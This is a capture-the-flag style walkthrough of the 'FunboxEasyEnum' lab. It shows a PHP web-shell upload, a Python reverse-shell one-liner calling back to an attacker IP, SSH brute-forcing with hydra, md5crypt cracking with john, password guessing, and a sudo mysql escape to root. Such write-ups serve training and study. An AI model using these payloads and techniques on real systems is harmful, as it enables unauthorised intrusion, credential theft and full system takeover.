---
title: "FunboxEasyEnum @ ProvenGround"
date: 2026-06-12
categories: [File Upload, Boot2Root, Easy]
tags: [PHP, sudo, priv esc]
image:
  path: /assets/blogger.png
---

---

# RECON

## PORT SCAN

```bash
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 d3:6c:ec:b6:95:a2:a9:19:4c:af:2d:e9:12:85:1c:70 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC+kBGmSf9XoQKKs6AxY9/an2Y0jVCkrzMaKw/C+PjEUKbG4cKHh+2dBzGQ5bKt1f3f/DZGz/dA5RJ9b7DrHuMAYCnwfC+fdOtQIdsnZoYwbs/2ZX2w2zo8xv9VldY0hthryhM9SPdFLXbQ9+UiObogfbgE72uzyFOAy1Mi2OVgSz7lmwB3D4NpCWCTAFnllbQa8b/qXcH5/PKo0XCTPZ4FbLEfuzGOLZsIX+t2a7s/IQw/HfBo89d+g7w6Yv7TDV9mXGJee72AiAIE1U1VbIT7PnfUduUpNdLJcPXBq/RTmnJ+psZya8m88Ihfe7RzAkNbVTp1eW3lKUbDh/PdVB25
|   256 be:44:f6:26:a1:85:90:61:43:1c:5b:43:2e:5a:b5:6a (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBMG1UEWkXPhLDXFOteYXHl0RwyICQhyVnPXVu8y68nZb+sB9tI9lpL78MHKUeSc7iV7QXNNYtmmOjm9sYx+FJEQ=
|   256 e6:54:72:d2:2f:33:94:83:d9:4f:81:c8:9a:51:83:c9 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIKeVGC/maZUcT/5hvbXmRXrNltnLtPS6br8A9cjoprhF
80/tcp open  http    syn-ack ttl 63 Apache httpd 2.4.29 ((Ubuntu))
|_http-title: Apache2 Ubuntu Default Page: It works
|_http-server-header: Apache/2.4.29 (Ubuntu)
| http-methods: 
|_  Supported Methods: GET POST OPTIONS HEAD
```

## Enumerating port 80

### Directory Brute-force

```bash
ffuf -u http://192.168.79.132/FUZZ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -e .php,.xml,.js -fs 10918

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.3.0
________________________________________________

 :: Method           : GET
 :: URL              : http://192.168.79.132/FUZZ
 :: Wordlist         : FUZZ: /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
 :: Extensions       : .php .xml .js 
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response size: 10918
________________________________________________

.php                    [Status: 403, Size: 279, Words: 20, Lines: 10, Duration: 3ms]
javascript              [Status: 301, Size: 321, Words: 20, Lines: 10, Duration: 1ms]
mini.php                [Status: 200, Size: 3828, Words: 152, Lines: 115, Duration: 2ms]
phpmyadmin              [Status: 301, Size: 321, Words: 20, Lines: 10, Duration: 0ms]
.php                    [Status: 403, Size: 279, Words: 20, Lines: 10, Duration: 1ms]
server-status           [Status: 403, Size: 279, Words: 20, Lines: 10, Duration: 0ms]
:: Progress: [882240/882240] :: Job [1/1] :: 28571 req/sec :: Duration: [0:00:34] :: Errors: 0 ::
```

<img width="1823" height="665" alt="image" src="https://github.com/user-attachments/assets/6bd86465-26eb-40fb-ad1f-e3e1f6544e1b" />


`/mini.php` is an upload functionality, all file uploaded there are saved to the web root(`/var/www/html`).

I create a file named `shell.php` with the content:

```bash
<?php system($_GET['cmd']) ?>
```

I then upload it to the website

<img width="1803" height="668" alt="image" src="https://github.com/user-attachments/assets/1ab3faa6-d3d7-409a-a3f0-2ac7164b6d16" />

Since we know our file is upload to web root we can trigger execution by accessing `http://192.168.79.132/shell.php?cmd=id`

<img width="1842" height="491" alt="image" src="https://github.com/user-attachments/assets/e9c5922d-6af9-49de-82f5-f536456dacd9" />

Command execution was confirm, We can then get RCE

## Getting RCE

I use the payload:

```bash
python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("10.13.79.50",1337));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("/bin/bash")'
```

<img width="1850" height="475" alt="image" src="https://github.com/user-attachments/assets/ed0580cd-17ad-4e1f-8a38-7cff1ace1952" />

I start my listener

```bash
nc -lvnp 1337
```

 I then get back shell

```bash
nc -lvnp 1337
Listening on 0.0.0.0 1337
Connection received on 192.168.79.132 57042
www-data@lab-pg-ubuntu18-funboxeasyenum-201-029:/var/www/html$ 

```

I spawn interactive shell

## Lateral movement

After a lot of enumeration that hit dead ends, I ran out of options.

Check lab briefing hinted that we have to guess `ssh` password

### Brute-forcing `SSH` password

I created a file that contains all users on the machine

```bash
cat users.txt 
goat
harry
karla
oracle
sally

```

I then brute-force using hydra

```bash
hydra -L users.txt -P /usr/share/wordlists/rockyou.txt ssh://192.168.79.132
Hydra v9.7 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-12-12 13:10:58
[WARNING] Many SSH configurations limit the number of parallel tasks, it is recommended to reduce the tasks: use -t 4
[DATA] max 16 tasks per 1 server, overall 16 tasks, 71721995 login tries (l:5/p:14344399), ~4482625 tries per task
[DATA] attacking ssh://192.168.79.132:22/
[STATUS] 282.00 tries/min, 282 tries in 00:01h, 71721720 to do in 4238:53h, 9 active
[STATUS] 249.33 tries/min, 748 tries in 00:03h, 71721254 to do in 4794:13h, 9 active
[STATUS] 233.29 tries/min, 1633 tries in 00:07h, 71720369 to do in 5123:56h, 9 active
[STATUS] 231.00 tries/min, 3465 tries in 00:15h, 71718537 to do in 5174:30h, 9 active

```

Oh shit, that’s gonna be a lot of try, I fall back to enumerations

Checking `/etc/passwd`, poor me fails to do that earlier

```bash
www-data@lab-pg-ubuntu18-funboxeasyenum-201-029:/home$ cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:100:102:systemd Network Management,,,:/run/systemd/netif:/usr/sbin/nologin
systemd-resolve:x:101:103:systemd Resolver,,,:/run/systemd/resolve:/usr/sbin/nologin
syslog:x:102:106::/home/syslog:/usr/sbin/nologin
messagebus:x:103:107::/nonexistent:/usr/sbin/nologin
_apt:x:104:65534::/nonexistent:/usr/sbin/nologin
lxd:x:105:65534::/var/lib/lxd/:/bin/false
uuidd:x:106:110::/run/uuidd:/usr/sbin/nologin
dnsmasq:x:107:65534:dnsmasq,,,:/var/lib/misc:/usr/sbin/nologin
landscape:x:108:112::/var/lib/landscape:/usr/sbin/nologin
pollinate:x:109:1::/var/cache/pollinate:/bin/false
sshd:x:110:65534::/run/sshd:/usr/sbin/nologin
karla:x:1000:1000:karla:/home/karla:/bin/bash
mysql:x:111:113:MySQL Server,,,:/nonexistent:/bin/false
harry:x:1001:1001:,,,:/home/harry:/bin/bash
sally:x:1002:1002:,,,:/home/sally:/bin/bash
goat:x:1003:1003:,,,:/home/goat:/bin/bash
oracle:$1$|O@GOeN\$PGb9VNu29e9s6dMNJKH/R0:1004:1004:,,,:/home/oracle:/bin/bash
lissy:x:1005:1005::/home/lissy:/bin/sh
ubuntu:x:1006:1007:Ubuntu:/home/ubuntu:/bin/bash

```

Notice oracle hash is hardcode

```bash
oracle:$1$|O@GOeN\$PGb9VNu29e9s6dMNJKH/R0:1004:1004:,,,:/home/oracle:/bin/bash
```

We can try to crack the hash

### Cracking oracle hash

I save the hash

```bash
$1$|O@GOeN\$PGb9VNu29e9s6dMNJKH/R0
```

Cracking the hash using john

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash
Created directory: /home/kali/.john
Warning: detected hash type "md5crypt", but the string is also recognized as "md5crypt-long"
Use the "--format=md5crypt-long" option to force loading these as that type instead
Using default input encoding: UTF-8
Loaded 1 password hash (md5crypt, crypt(3) $1$ (and variants) [MD5 256/256 AVX2 8x3])
Will run 2 OpenMP threads
Note: Passwords longer than 5 [worst case UTF-8] to 15 [ASCII] rejected
Press 'q' or Ctrl-C to abort, 'h' for help, almost any other key for status
hiphop           (?)     
1g 0:00:00:00 DONE (2026-12-12 13:37) 50.00g/s 19200p/s 19200c/s 19200C/s alyssa..michael1
Use the "--show" option to display all of the cracked passwords reliably
Session completed
                   
```

Password got crack to `hiphop`

I then authenticate as oracle

```bash
www-data@lab-pg-ubuntu18-funboxeasyenum-201-029:/home$ su oracle
Password: 
su: Authentication failure
www-data@lab-pg-ubuntu18-funboxeasyenum-201-029:/home$ ^C
www-data@lab-pg-ubuntu18-funboxeasyenum-201-029:/home$ su oracle
Password: 
oracle@lab-pg-ubuntu18-funboxeasyenum-201-029:/home$ id
uid=1004(oracle) gid=1004(oracle) groups=1004(oracle)
oracle@lab-pg-ubuntu18-funboxeasyenum-201-029:/home$ 

```

Lol, I have no special access… seems I lost in rabbit hole again

Well, it common with proven ground labs, username is going to be same as password(from previous lab lab exprience)

Trying my luck, I figure out that goat password is `goat` (the user might truly be a goat for using such password)

```bash
oracle@lab-pg-ubuntu18-funboxeasyenum-201-029:/$ su goat
Password: 
goat@lab-pg-ubuntu18-funboxeasyenum-201-029:/$ id
uid=1003(goat) gid=1003(goat) groups=1003(goat),111(ssh)
goat@lab-pg-ubuntu18-funboxeasyenum-201-029:/$ 
```

```bash
goat@lab-pg-ubuntu18-funboxeasyenum-201-029:/$ sudo -l
Matching Defaults entries for goat on lab-pg-ubuntu18-funboxeasyenum-201-029:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User goat may run the following commands on
        lab-pg-ubuntu18-funboxeasyenum-201-029:
    (root) NOPASSWD: /usr/bin/mysql
```

Running `sudo -l` shows `goat` have permission to run `mysql` as root

## Privilege Escalation

We can drop root shell using `mysql`:

```bash
goat@lab-pg-ubuntu18-funboxeasyenum-201-029:/$ sudo mysql -e '\! /bin/sh'
# id
uid=0(root) gid=0(root) groups=0(root)
# 
```

ROOT ACCESS GAINED!
